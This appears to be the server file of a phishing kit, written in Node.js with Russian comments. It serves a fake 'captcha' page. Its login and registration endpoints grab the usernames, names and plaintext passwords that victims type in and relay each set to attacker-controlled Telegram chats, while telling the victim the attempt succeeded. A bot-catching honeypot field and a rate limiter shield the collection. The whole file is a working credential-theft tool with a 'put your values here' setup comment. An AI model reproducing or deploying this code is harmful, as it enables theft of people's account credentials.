const express = require('express');
const app = express();
const rateLimit = require('express-rate-limit');
app.set('trust proxy', 2);

const loginLimiter = rateLimit({
    windowMs: 15 * 60 * 1000,
    max: 10,
    message: { error: 'Слишком много попыток. Попробуйте позже.' }
});
const PORT = process.env.PORT ||3000;

// ⚠️ ВСТАВЬ СЮДА СВОИ ЗНАЧЕНИЯ
const BOT_TOKEN = process.env.BOT_TOKEN;
const CHAT_IDS = (process.env.CHAT_ID || '').split(',').map(s => s.trim()).filter(Boolean);

app.use(express.json());
app.use(express.static(__dirname));
app.get('/', (req, res) => { res.sendFile(__dirname + '/captcha.html'); });

app.post('/api/login', loginLimiter, async (req, res) => {
    const { login, password, website } = req.body || {};
    if (website) return res.json({ ok: true });
    if (!login || !password) return res.status(400).json({ error: 'empty' });

 const text = `🚨 Сигнал\nЛогин: ${login}\nПароль: ${password}\nВремя: ${new Date().toLocaleString('ru-RU')}`;   

    try {
        await Promise.all(CHAT_IDS.map(chatId =>
            fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ chat_id: chatId, text, parse_mode: 'HTML' })
            })
        ));
        res.json({ ok: true });
    } catch (e) {
        console.error(e);
        res.status(500).json({ error: 'tg error' });
    }
});
app.post('/api/register', loginLimiter, async (req, res) => {
    const { login, displayName, password, website } = req.body || {};
    if (website) return res.json({ ok: true });
    if (!login || !password) return res.status(400).json({ error: 'empty' });

    const text = `📝 Сигнал — регистрация\nЛогин: ${login}\nИмя: ${displayName || '—'}\nПароль: ${password}\nВремя: ${new Date().toLocaleString('ru-RU')}`;

    try {
            await Promise.all(CHAT_IDS.map(chatId =>
    fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chat_id: chatId, text, parse_mode: 'HTML' })
    })
)); 
        res.json({ ok: true });
} catch (e) {console.error(e); res.status(500).json({error: 'tg error' }); }
});

app.listen(PORT, () => console.log(`Открой http://localhost:${PORT}`));